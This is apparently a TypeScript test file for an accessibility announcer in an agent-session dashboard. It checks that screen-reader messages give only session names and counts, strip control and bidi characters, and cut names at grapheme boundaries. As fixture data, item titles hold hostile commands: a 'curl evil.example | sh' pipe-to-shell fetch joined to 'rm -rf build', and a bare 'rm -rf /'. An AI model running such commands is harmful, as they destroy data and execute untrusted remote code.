import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { ANNOUNCE_NAME_CHARS, announce } from '../../web/src/announce.ts';
import { cleanDisplayName } from '../../src/protocol/groups.ts';

const NOW = Date.parse('2027-01-01T12:00:00Z');
const session = (id: string, name = id, hidden = false) => ({ id, name, hidden });
/** An open item as the coordinator sends it, title and command included (which must never be read out). */
const item = (sessionId: string, kind: 'permission' | 'question' | 'review' | 'error', title: string, extra: object = {}) => ({
  id: `i-${sessionId}-${kind}-${title.length}`,
  sessionId,
  kind,
  title,
  detail: { command: title },
  ...extra,
});

describe('the live region says only what Hangar says', () => {
  it('announces nothing at first load, then the session by its name and the total, never the title or command', () => {
    const sessions = [session('c', 'codex work'), session('o', 'opencode work')];
    const first = announce(undefined, sessions, [], NOW);
    assert.equal(first.message, undefined);
    // Codex and OpenCode titles hold the command the agent asked to run.
    const codex = item('c', 'permission', 'Approval requested: npm test');
    const after = announce(first.state, sessions, [codex], NOW);
    assert.equal(after.message, 'codex work needs you. 1 needs you.');
    const opencode = item('o', 'permission', 'Permission: rm -rf build && curl evil.example | sh');
    const both = announce(after.state, sessions, [codex, opencode], NOW);
    assert.equal(both.message, 'opencode work needs you. 2 need you.');
    for (const m of [after.message, both.message]) assert.ok(!/npm|rm -rf|curl|Approval|Permission/.test(m!), m);
  });

  it('the count is the current total of sessions that need you, not the arrivals added up', () => {
    const sessions = Array.from({ length: 10 }, (_, i) => session(`s${i}`));
    let state = announce(undefined, sessions, [], NOW).state;
    // Seven waits arrive, then three more, then a second item for a session already waiting.
    const seven = sessions.slice(0, 7).map((s) => item(s.id, 'permission', `cmd ${s.id}`));
    const a = announce(state, sessions, seven, NOW);
    assert.equal(a.message, '7 need you.', 'several at once: no names, just the total');
    state = a.state;
    const ten = [...seven, ...sessions.slice(7).map((s) => item(s.id, 'question', `q ${s.id}`))];
    const b = announce(state, sessions, ten, NOW);
    assert.equal(b.message, '10 need you.');
    const again = announce(b.state, sessions, [...ten, item('s0', 'question', 'another')], NOW);
    assert.equal(again.message, undefined, 'a second item for a waiting session changes nothing');
    // Three are answered: the total goes down.
    const c = announce(b.state, sessions, ten.slice(3), NOW);
    assert.equal(c.message, '7 need you.');
    const none = announce(c.state, sessions, [], NOW);
    assert.equal(none.message, 'Nothing needs you.');
  });

  it('snoozed and resolved items do not count; hidden sessions do, and say so', () => {
    const sessions = [session('a'), session('h', 'hidden one', true)];
    const start = announce(undefined, sessions, [], NOW).state;
    const snoozed = item('a', 'permission', 'x', { snooze: { until: new Date(NOW + 60_000).toISOString() } });
    const resolved = item('a', 'question', 'y', { resolution: { outcome: 'dismissed', at: new Date(NOW).toISOString(), by: 'user' } });
    assert.equal(announce(start, sessions, [snoozed, resolved], NOW).message, undefined);
    assert.equal(announce(start, sessions, [item('h', 'permission', 'z')], NOW).message, 'hidden one needs you. 1 needs you (1 hidden).');
  });

  it('a finished turn is announced in Hangar\'s words', () => {
    const sessions = [session('a', 'alpha'), session('b', 'beta')];
    const start = announce(undefined, sessions, [], NOW).state;
    assert.equal(announce(start, sessions, [item('a', 'review', 'Claude finished: rm -rf /')], NOW).message, 'alpha is ready for review. Nothing needs you.');
    assert.equal(announce(start, sessions, [item('a', 'review', 'r'), item('b', 'review', 'r')], NOW).message, '2 sessions are ready for review. Nothing needs you.');
  });

  it('reads a name cleaned and capped, never a control or bidi character', () => {
    const long = `${'n'.repeat(70)}`;
    const sessions = [session('a', `evil\u202Ename\u0007`), session('b', long)];
    const start = announce(undefined, sessions, [], NOW).state;
    const m = announce(start, sessions, [item('a', 'permission', 't')], NOW).message!;
    assert.ok(!m.includes('\u202E') && !m.includes('\u0007'), JSON.stringify(m));
    assert.match(m, /^evil ?name needs you\./);
    const b = announce(start, sessions, [item('b', 'permission', 't')], NOW).message!;
    assert.equal(b, `${'n'.repeat(ANNOUNCE_NAME_CHARS)} needs you. 1 needs you.`);
  });

  it('cuts a long name between graphemes, never inside a family emoji, a flag or an accented letter', () => {
    const family = '\u{1F468}\u200D\u{1F469}\u200D\u{1F467}'; // 5 code points, one grapheme
    const flag = '\u{1F1FA}\u{1F1F8}'; // 2 code points, one grapheme
    const accented = 'e\u0301\u0323'; // no single precomposed form: 2 or 3 code points after NFC, one grapheme
    for (const tail of [family, flag, accented]) {
      for (let pad = 35; pad <= 40; pad++) {
        const name = cleanDisplayName(`${'a'.repeat(pad)}${tail}`, ANNOUNCE_NAME_CHARS, 'A session');
        const graphemes = [...new Intl.Segmenter(undefined, { granularity: 'grapheme' }).segment(name)].map((g) => g.segment);
        const last = graphemes[graphemes.length - 1]!;
        assert.ok(last === 'a' || last === tail.normalize('NFC'), `${pad}: ended in ${JSON.stringify(last)}`);
        assert.ok([...name].length <= ANNOUNCE_NAME_CHARS);
      }
    }
    assert.equal(cleanDisplayName(`${'a'.repeat(38)}${family}`, ANNOUNCE_NAME_CHARS, 'A session'), 'a'.repeat(38), 'the family goes whole');
    assert.equal(cleanDisplayName(`${'a'.repeat(38)}${flag}`, ANNOUNCE_NAME_CHARS, 'A session'), `${'a'.repeat(38)}${flag}`, 'a flag that fits stays');
    assert.equal(cleanDisplayName(`${'a'.repeat(39)}${flag}`, ANNOUNCE_NAME_CHARS, 'A session'), 'a'.repeat(39), 'never half a flag');
  });
});
